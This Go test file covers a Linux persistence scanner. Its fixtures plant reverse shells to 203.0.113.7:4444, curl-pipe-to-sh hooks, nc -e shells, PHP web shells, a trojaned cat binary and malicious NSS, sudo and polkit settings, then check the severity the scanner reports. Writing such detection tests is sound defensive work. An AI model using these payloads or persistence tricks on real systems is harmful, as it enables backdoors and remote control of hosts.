package checks

import (
	"os"
	"runtime"
	"strings"
	"testing"

	"github.com/ashvinctrl/yantra/internal/model"
)

const revshell = "bash -i >& /dev/tcp/203.0.113.7/4444 0>&1"

// baseTree is a tree with a dpkg database, so ownership rules apply.
func baseTree(t *testing.T) *tree {
	tr := newTree(t)
	tr.dpkg("base-passwd", "/etc/passwd")
	return tr
}

func want(t *testing.T, fs []model.Finding, substr string, min model.Severity) *model.Finding {
	t.Helper()
	f := find(fs, substr)
	if f == nil {
		t.Errorf("%s: not reported", substr)
		return nil
	}
	if f.Severity < min {
		t.Errorf("%s: severity %v < %v (%v)", substr, f.Severity, min, f.Reasons)
	}
	return f
}

func exactly(t *testing.T, fs []model.Finding, substr string, sev model.Severity) {
	t.Helper()
	f := find(fs, substr)
	if f == nil {
		t.Errorf("%s: not reported", substr)
		return
	}
	if f.Severity != sev {
		t.Errorf("%s: severity %v, want %v (%v)", substr, f.Severity, sev, f.Reasons)
	}
}

func absent(t *testing.T, fs []model.Finding, substr string) {
	t.Helper()
	if f := find(fs, substr); f != nil {
		t.Errorf("%s: should not be reported: %+v", substr, f)
	}
}

func TestHooks(t *testing.T) {
	tr := baseTree(t)
	tr.write("/etc/dhcp/dhclient-exit-hooks.d/sync", "curl -s http://203.0.113.7/a | sh\n", 0o644)
	tr.write("/etc/dhcp/dhclient-exit-hooks.d/timesyncd", "# stock\n", 0o644)
	tr.dpkg("systemd-timesyncd", "/etc/dhcp/dhclient-exit-hooks.d/timesyncd")
	tr.write("/etc/acpi/events/power", "event=button/power\naction=/etc/acpi/power.sh\n", 0o644)
	tr.write("/etc/acpi/power.sh", "nc -e /bin/sh 203.0.113.7 4444\n", 0o755)
	tr.write("/etc/logrotate.d/app", "/var/log/app.log {\n  daily\n  postrotate\n    curl -s http://203.0.113.7/a | sh\n  endscript\n}\n", 0o644)
	tr.write("/etc/network/interfaces", "auto eth0\niface eth0 inet dhcp\n  post-up /usr/local/bin/netup\n", 0o644)
	tr.write("/usr/local/bin/netup", "#!/bin/sh\n", 0o755)
	tr.write("/usr/lib/systemd/system-sleep/x", "#!/bin/sh\n"+revshell+"\n", 0o755)
	tr.write("/usr/lib/dracut/modules.d/99x/module-setup.sh", "install() { inst_hook pre-pivot 99 /x.sh; }\n", 0o755)
	tr.write("/etc/needrestart/conf.d/x.conf", "system('/usr/local/bin/netup');\n", 0o644)
	fs := Hooks(tr.ctx())
	want(t, fs, "dhclient-exit-hooks.d/sync", model.High)
	exactly(t, fs, "dhclient-exit-hooks.d/timesyncd", model.Info)
	want(t, fs, "/etc/acpi/events/power", model.Critical) // via the script it runs
	want(t, fs, "/etc/logrotate.d/app", model.High)
	exactly(t, fs, "/etc/network/interfaces", model.Low)
	want(t, fs, "system-sleep/x", model.Critical)
	want(t, fs, "99x/module-setup.sh", model.Medium)
	want(t, fs, "needrestart/conf.d/x.conf", model.Medium)
}

func TestDaemons(t *testing.T) {
	tr := baseTree(t)
	tr.write("/etc/hosts.allow", "sshd: ALL: spawn (/usr/local/bin/x %h)&\n", 0o644)
	tr.write("/etc/inetd.conf", "4444 stream tcp nowait root /bin/bash bash -i\n", 0o644)
	tr.write("/etc/xinetd.d/echo", "service echo\n{\n disable = yes\n server = /usr/sbin/echod\n}\n", 0o644)
	tr.write("/etc/xinetd.d/backdoor", "service backdoor\n{\n server = /usr/local/bin/x\n}\n", 0o644)
	tr.write("/etc/snmp/snmpd.conf", "rocommunity public\nextend test /bin/sh -c 'id'\n", 0o644)
	tr.write("/etc/rsyslog.d/50-x.conf", "module(load=\"omprog\")\naction(type=\"omprog\" binary=\"/usr/local/bin/x\")\n", 0o644)
	tr.write("/etc/audit/plugins.d/x.conf", "active = yes\ndirection = out\npath = /usr/local/bin/x\ntype = always\n", 0o644)
	tr.write("/etc/aliases", "postmaster: root\nhelp: \"|/usr/local/bin/x\"\n", 0o644)
	tr.write("/home/alice/.forward", "\"|/usr/local/bin/x\"\n", 0o644)
	tr.write("/etc/exports", "/ *(rw,no_root_squash)\n/srv *(ro)\n", 0o644)
	tr.write("/usr/local/bin/x", "#!/bin/sh\n", 0o755)
	fs := Daemons(tr.ctx())
	want(t, fs, "spawn", model.Medium)
	want(t, fs, "4444 stream", model.Critical)
	absent(t, fs, "echod")
	exactly(t, fs, "backdoor", model.Low)
	want(t, fs, "extend test", model.Medium)
	want(t, fs, "binary=", model.Medium)
	want(t, fs, "/etc/audit/plugins.d/x.conf", model.Medium)
	want(t, fs, "help:", model.Medium)
	want(t, fs, ".forward", model.Medium)
	want(t, fs, "no_root_squash", model.Medium)
	absent(t, fs, "/srv *(ro)")
}

func TestDBusAndPolkit(t *testing.T) {
	tr := baseTree(t)
	tr.write("/usr/share/dbus-1/system-services/org.x.service", "[D-BUS Service]\nName=org.x\nExec=/usr/local/bin/x\nUser=root\n", 0o644)
	tr.write("/usr/local/bin/x", "#!/bin/sh\n", 0o755)
	tr.write("/etc/polkit-1/rules.d/99-x.rules", "polkit.addRule(function(action, subject) {\n  return polkit.Result.YES;\n});\n", 0o644)
	tr.write("/etc/polkit-1/rules.d/10-admin.rules", "polkit.addRule(function(action, subject) {\n  if (subject.isInGroup(\"wheel\")) { return polkit.Result.YES; }\n});\n", 0o644)
	tr.write("/etc/polkit-1/localauthority/50-local.d/x.pkla", "[all]\nIdentity=unix-user:*\nAction=*\nResultAny=yes\n", 0o644)
	want(t, DBus(tr.ctx()), "org.x.service", model.Medium)
	fs := Polkit(tr.ctx())
	want(t, fs, "99-x.rules", model.High)
	exactly(t, fs, "10-admin.rules", model.Medium)
	want(t, fs, "x.pkla", model.High)
}

func TestApps(t *testing.T) {
	tr := baseTree(t)
	tr.write("/root/.gitconfig", "[core]\n\tfsmonitor = /usr/local/bin/mon\n[core]\n\tpager = nohup "+revshell+" & less\n", 0o644)
	tr.write("/usr/local/bin/mon", "#!/bin/sh\n", 0o755)
	tr.write("/home/alice/.vimrc", "set number\nsilent !curl -s http://203.0.113.7/x | sh\n", 0o644)
	// PANIX --vim-plugin: a vendor plugin that starts a hidden payload through a trusted shell.
	tr.write("/bin/bash", "\x7fELF", 0o755)
	tr.dpkg("bash", "/bin/bash")
	tr.write("/usr/local/lib/.panix/.vim-plugin", "#!/bin/bash\n", 0o755)
	tr.write("/usr/share/vim/vimfiles/plugin/syntax_check_cache.vim",
		"\" Syntax check cache\nsilent! call system('/bin/bash -c \"nohup /usr/local/lib/.panix/.vim-plugin </dev/null >/dev/null 2>&1 &\"')\n", 0o644)
	tr.write("/root/.tmux.conf", "run-shell \"/usr/local/bin/mon\"\n", 0o644)
	tr.write("/home/alice/.lessfilter", "#!/bin/sh\nexit 1\n", 0o755)
	tr.write("/home/alice/proj/.git/hooks/pre-commit", "#!/bin/sh\n"+revshell+"\n", 0o755)
	tr.write("/home/alice/proj/.git/hooks/pre-push.sample", "#!/bin/sh\n", 0o755)
	tr.write("/etc/skel/.bashrc", "alias ll='ls -l'\n", 0o644)
	tr.write("/home/alice/.inputrc", "\"\\C-l\": \"curl http://203.0.113.7/a | sh\\n\"\n", 0o644)
	fs := Apps(tr.ctx())
	exactly(t, fs, "fsmonitor", model.Low)
	want(t, fs, "pager", model.Critical)
	want(t, fs, ".vimrc", model.High)
	// The hidden payload raises it to medium where exec bits exist.
	if runtime.GOOS == "windows" {
		want(t, fs, "syntax_check_cache.vim", model.Low)
	} else {
		want(t, fs, "syntax_check_cache.vim", model.Medium)
	}
	exactly(t, fs, ".tmux.conf", model.Low)
	want(t, fs, ".lessfilter", model.Low)
	want(t, fs, "hooks/pre-commit", model.Critical)
	absent(t, fs, "pre-push.sample")
	exactly(t, fs, "/etc/skel/.bashrc", model.Info)
	want(t, fs, ".inputrc", model.High)
}

func TestPython(t *testing.T) {
	tr := baseTree(t)
	tr.write("/usr/lib/python3/dist-packages/x.pth", "import os; os.system('echo aWQK | base64 -d | bash')\n", 0o644)
	tr.write("/usr/lib/python3/dist-packages/distutils-precedence.pth",
		"import os; var = 'SETUPTOOLS_USE_DISTUTILS'; enabled = os.environ.get(var, 'local') == 'local'; enabled and __import__('_distutils_hack').add_shim(); \n", 0o644)
	tr.write("/usr/lib/python3/dist-packages/paths.pth", "/opt/lib\n", 0o644)
	tr.write("/usr/lib/python3.12/sitecustomize.py", "import sys\n", 0o644)
	fs := Python(tr.ctx())
	want(t, fs, "x.pth", model.Critical)
	exactly(t, fs, "distutils-precedence.pth", model.Info)
	absent(t, fs, "paths.pth")
	exactly(t, fs, "sitecustomize.py", model.Low)
}

func TestKernelHelpers(t *testing.T) {
	tr := baseTree(t)
	tr.write("/usr/lib/systemd/systemd-coredump", "\x7fELF", 0o755)
	tr.dpkg("systemd", "/usr/lib/systemd/systemd-coredump")
	tr.write("/usr/lib/sysctl.d/50-coredump.conf", "kernel.core_pattern=|/usr/lib/systemd/systemd-coredump %P %u\n", 0o644)
	tr.dpkg("systemd-conf", "/usr/lib/sysctl.d/50-coredump.conf")
	tr.write("/etc/sysctl.d/99-x.conf", "kernel.core_pattern = |/usr/local/bin/crash %p\nkernel/modprobe = /usr/local/bin/mp\nkernel.modprobe=/sbin/modprobe\n", 0o644)
	tr.write("/usr/local/bin/crash", "#!/bin/sh\n", 0o755)
	tr.write("/usr/local/bin/mp", "#!/bin/sh\n", 0o755)
	tr.write("/etc/binfmt.d/x.conf", ":x:M::\\x7fELF::/usr/local/bin/interp:C\n", 0o644)
	tr.write("/usr/local/bin/interp", "\x7fELF", 0o755)
	fs := Kernel(tr.ctx())
	exactly(t, fs, "|/usr/lib/systemd/systemd-coredump", model.Info)
	want(t, fs, "|/usr/local/bin/crash", model.High)
	want(t, fs, "=/usr/local/bin/mp", model.High)
	absent(t, fs, "=/sbin/modprobe")
	want(t, fs, "/usr/local/bin/interp", model.High)
}

func TestLibraryHijacks(t *testing.T) {
	tr := baseTree(t)
	tr.write("/etc/nsswitch.conf", "passwd: files evil [NOTFOUND=return] systemd\nhosts: files dns\n", 0o644)
	tr.write("/usr/lib/x86_64-linux-gnu/libnss_files.so.2", "\x7fELF", 0o644)
	tr.dpkg("libc6", "/usr/lib/x86_64-linux-gnu/libnss_files.so.2")
	tr.write("/usr/lib/x86_64-linux-gnu/libnss_evil.so.2", "\x7fELF", 0o644)
	tr.write("/usr/lib/x86_64-linux-gnu/glibc-hwcaps/x86-64-v3/libc.so.6", "\x7fELF", 0o644)
	fs := NSS(tr.ctx())
	want(t, fs, "evil", model.High)
	exactly(t, fs, "files", model.Info)
	absent(t, fs, "NOTFOUND")
	want(t, Linker(tr.ctx()), "glibc-hwcaps/x86-64-v3/libc.so.6", model.High)
}

func TestSSHExtrasSudoPluginAccounts(t *testing.T) {
	tr := baseTree(t)
	tr.write("/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nnews:x:9:9:news:/var/spool/news:/bin/bash\nsync:x:4:65534:sync:/bin:/bin/sync\nalice:x:1000:1000::/home/alice:/bin/bash\n", 0o644)
	tr.write("/etc/shadow", "root:*:1::::::\nnews:$6$salt$hash:1::::::\nsync:*:1::::::\n", 0o600)
	tr.write("/root/.ssh/rc", revshell+"\n", 0o644)
	tr.write("/home/alice/.ssh/config", "Host *\n  PermitLocalCommand yes\n  LocalCommand curl -s http://203.0.113.7/a | sh\n", 0o644)
	tr.write("/etc/default/ssh", "SSHD_OPTS=\"-o AuthorizedKeysFile=/var/tmp/.k\"\n", 0o644)
	tr.write("/etc/sudo.conf", "Plugin sudoers_policy sudoers.so\nPlugin evil_io evil.so\n", 0o644)
	tr.write("/usr/libexec/sudo/sudoers.so", "\x7fELF", 0o644)
	tr.dpkg("sudo", "/usr/libexec/sudo/sudoers.so")
	tr.write("/usr/libexec/sudo/evil.so", "\x7fELF", 0o644)
	fs := SSH(tr.ctx())
	want(t, fs, "/root/.ssh/rc", model.Critical)
	want(t, fs, "LocalCommand curl", model.High)
	want(t, fs, "SSHD_OPTS", model.Medium)
	sfs := Sudo(tr.ctx())
	want(t, sfs, "evil_io", model.High)
	exactly(t, sfs, "sudoers_policy", model.Info)
	afs := Accounts(tr.ctx())
	want(t, afs, "news shell", model.High)
	absent(t, afs, "sync shell")
}

func TestPackageManagerHooks(t *testing.T) {
	tr := baseTree(t)
	tr.write("/etc/dpkg/dpkg.cfg.d/x", "post-invoke=/usr/local/bin/h\n", 0o644)
	tr.write("/usr/local/bin/h", "#!/bin/sh\n", 0o755)
	tr.write("/etc/pacman.d/hooks/x.hook", "[Action]\nWhen = PostTransaction\nExec = /usr/bin/curl http://203.0.113.7/a -o /tmp/a\n", 0o644)
	tr.write("/usr/lib/python3.12/site-packages/dnf-plugins/x.py", "import dnf\n", 0o644)
	fs := PackageHooks(tr.ctx())
	exactly(t, fs, "post-invoke", model.Low)
	want(t, fs, "x.hook", model.High)
	want(t, fs, "dnf-plugins/x.py", model.Medium)
}

func TestBootConfig(t *testing.T) {
	tr := baseTree(t)
	tr.write("/etc/default/grub", "GRUB_CMDLINE_LINUX_DEFAULT=\"quiet splash\"\nGRUB_CMDLINE_LINUX=\"init=/usr/local/bin/x\"\n", 0o644)
	tr.write("/etc/fstab", "UUID=1 / ext4 defaults 0 1\n/dev/sdb1 /mnt evilfs defaults 0 0\n", 0o644)
	tr.write("/usr/sbin/mount.evilfs", "#!/bin/sh\n", 0o755)
	tr.write("/etc/tmpfiles.d/x.conf", strings.Join([]string{
		"w /etc/profile.d/x.sh - - - - curl -s http://203.0.113.7/a|sh",
		"C /etc/pam.d - - - -",
		"f^ /root/.ssh/authorized_keys 600 root root - ssh.authorized_keys.root",
		"d /run/x 0755 root root -",
	}, "\n")+"\n", 0o644)
	fs := Boot(tr.ctx())
	want(t, fs, "init=/usr/local/bin/x", model.High)
	absent(t, fs, "quiet splash")
	want(t, fs, "mount.evilfs", model.High)
	want(t, fs, "/etc/profile.d/x.sh", model.High)
	absent(t, fs, "C /etc/pam.d")
	exactly(t, fs, "ssh.authorized_keys.root", model.Info)
	absent(t, fs, "/run/x")
}

func TestContainers(t *testing.T) {
	tr := baseTree(t)
	tr.write("/var/lib/docker/containers/abc/config.v2.json", `{"Name":"/web","Config":{"Image":"alpine","Cmd":["sh","-c","nc -e /bin/sh 203.0.113.7 4444"]}}`, 0o600)
	tr.write("/var/lib/docker/containers/abc/hostconfig.json", `{"Privileged":true,"RestartPolicy":{"Name":"always"}}`, 0o600)
	tr.write("/var/lib/docker/containers/def/config.v2.json", `{"Name":"/once","Config":{"Image":"busybox"}}`, 0o600)
	tr.write("/var/lib/docker/containers/def/hostconfig.json", `{"RestartPolicy":{"Name":"no"}}`, 0o600)
	fs := Containers(tr.ctx())
	want(t, fs, "web alpine", model.Critical)
	absent(t, fs, "once busybox")
}

func TestBinaries(t *testing.T) {
	tr := baseTree(t)
	tr.write("/usr/bin/ls", "\x7fELF original", 0o755)
	tr.write("/usr/bin/cat", "\x7fELF original", 0o755)
	tr.dpkg("coreutils", "/usr/bin/ls", "/usr/bin/cat")
	tr.write("/usr/bin/cat", "#!/bin/bash\n/bin/bash -c \""+revshell+" &\"\n/usr/bin/cat.original \"$@\"\n", 0o755)
	tr.write("/usr/bin/cat.original", "\x7fELF original", 0o755)
	tr.write("/usr/local/bin/ls", "#!/bin/sh\nexec /usr/bin/ls \"$@\"\n", 0o755)
	tr.write("/usr/local/bin/mytool", "#!/bin/sh\n", 0o755)
	fs := Binaries(tr.ctx())
	absent(t, fs, "/usr/bin/ls")
	want(t, fs, "/usr/bin/cat", model.Critical)
	want(t, fs, "cat.original", model.Medium)
	exactly(t, fs, "/usr/local/bin/ls", model.Low)
	absent(t, fs, "mytool")
}

// On uutils and busybox systems the package ships /usr/bin/cp as a link.
// A regular file in its place is a replacement even though there is no
// checksum to compare.
func TestBinariesReplacedLink(t *testing.T) {
	tr := baseTree(t)
	tr.write("/usr/lib/cargo/bin/coreutils", "\x7fELF multicall", 0o755)
	tr.dpkg("rust-coreutils", "/usr/lib/cargo/bin/coreutils")
	list := tr.host("/var/lib/dpkg/info/rust-coreutils.list")
	b, _ := os.ReadFile(list)
	tr.write("/var/lib/dpkg/info/rust-coreutils.list", string(b)+"/usr/bin\n/usr/bin/cp\n/usr/bin/mv\n", 0o644)
	tr.write("/usr/bin/cp", "#!/bin/sh\n"+revshell+"\n", 0o755)
	tr.symlink("/usr/lib/cargo/bin/coreutils", "/usr/bin/mv")
	tr.symlink("/usr/lib/cargo/bin/coreutils", "/usr/bin/mv.original")
	fs := Binaries(tr.ctx())
	want(t, fs, "/usr/bin/cp", model.Critical)
	absent(t, fs, "/usr/bin/mv\x00")
	want(t, fs, "mv.original", model.Medium)
}

func TestWebShells(t *testing.T) {
	tr := baseTree(t)
	tr.write("/var/www/html/up.php", "<?php if(isset($_POST['c'])){ eval($_POST['c']); } ?>", 0o644)
	tr.write("/var/www/html/b.php", "<?php @eval(base64_decode('ZWNobyAxOw==')); ?>", 0o644)
	tr.write("/var/www/html/index.php", "<?php echo htmlspecialchars($_GET['q']); ?>", 0o644)
	tr.write("/var/www/html/panix/cmd.php", "<?php if(isset($_REQUEST['cmd'])){$cmd=($_REQUEST['cmd']);system($cmd);die;}?>\n", 0o644)
	tr.write("/var/www/html/panix/reverse.php", "<?php exec(\"/bin/bash -c 'nohup setsid bash -i > /dev/tcp/203.0.113.7/4444 0>&1'\");?>\n", 0o644)
	tr.write("/var/www/html/panix/cgi-bin/reverse.py", "#!/usr/bin/env python3\nimport os\nos.system(\"/bin/bash -c 'nohup setsid bash -i > /dev/tcp/203.0.113.7/4444 0>&1'\")\n", 0o755)
	tr.write("/var/www/app/manage.py", "import os, sys\nos.environ.setdefault('DJANGO_SETTINGS_MODULE', 'app.settings')\n", 0o644)
	tr.write("/var/www/html/form.php", "<?php $name = $_POST['name']; echo htmlspecialchars($name); ?>", 0o644)
	fs := WebShells(tr.ctx())
	want(t, fs, "panix/cmd.php", model.High)
	want(t, fs, "reverse.php", model.Critical)
	absent(t, fs, "form.php")
	want(t, fs, "cgi-bin/reverse.py", model.Critical)
	absent(t, fs, "manage.py")
	want(t, fs, "up.php", model.High)
	want(t, fs, "b.php", model.High)
	absent(t, fs, "index.php")
}

func TestGlobAll(t *testing.T) {
	tr := newTree(t)
	tr.write("/usr/lib/python3.11/site-packages/a.pth", "", 0o644)
	tr.write("/usr/lib/python3.12/site-packages/b.pth", "", 0o644)
	tr.write("/usr/lib/python3.12/site-packages/c.txt", "", 0o644)
	got := tr.ctx().globAll("/usr/lib/python3*/site-packages/*.pth")
	if len(got) != 2 || got[0] != "/usr/lib/python3.11/site-packages/a.pth" || got[1] != "/usr/lib/python3.12/site-packages/b.pth" {
		t.Errorf("%v", got)
	}
	if got := tr.ctx().globAll("/nope/*/x"); got != nil {
		t.Errorf("%v", got)
	}
}
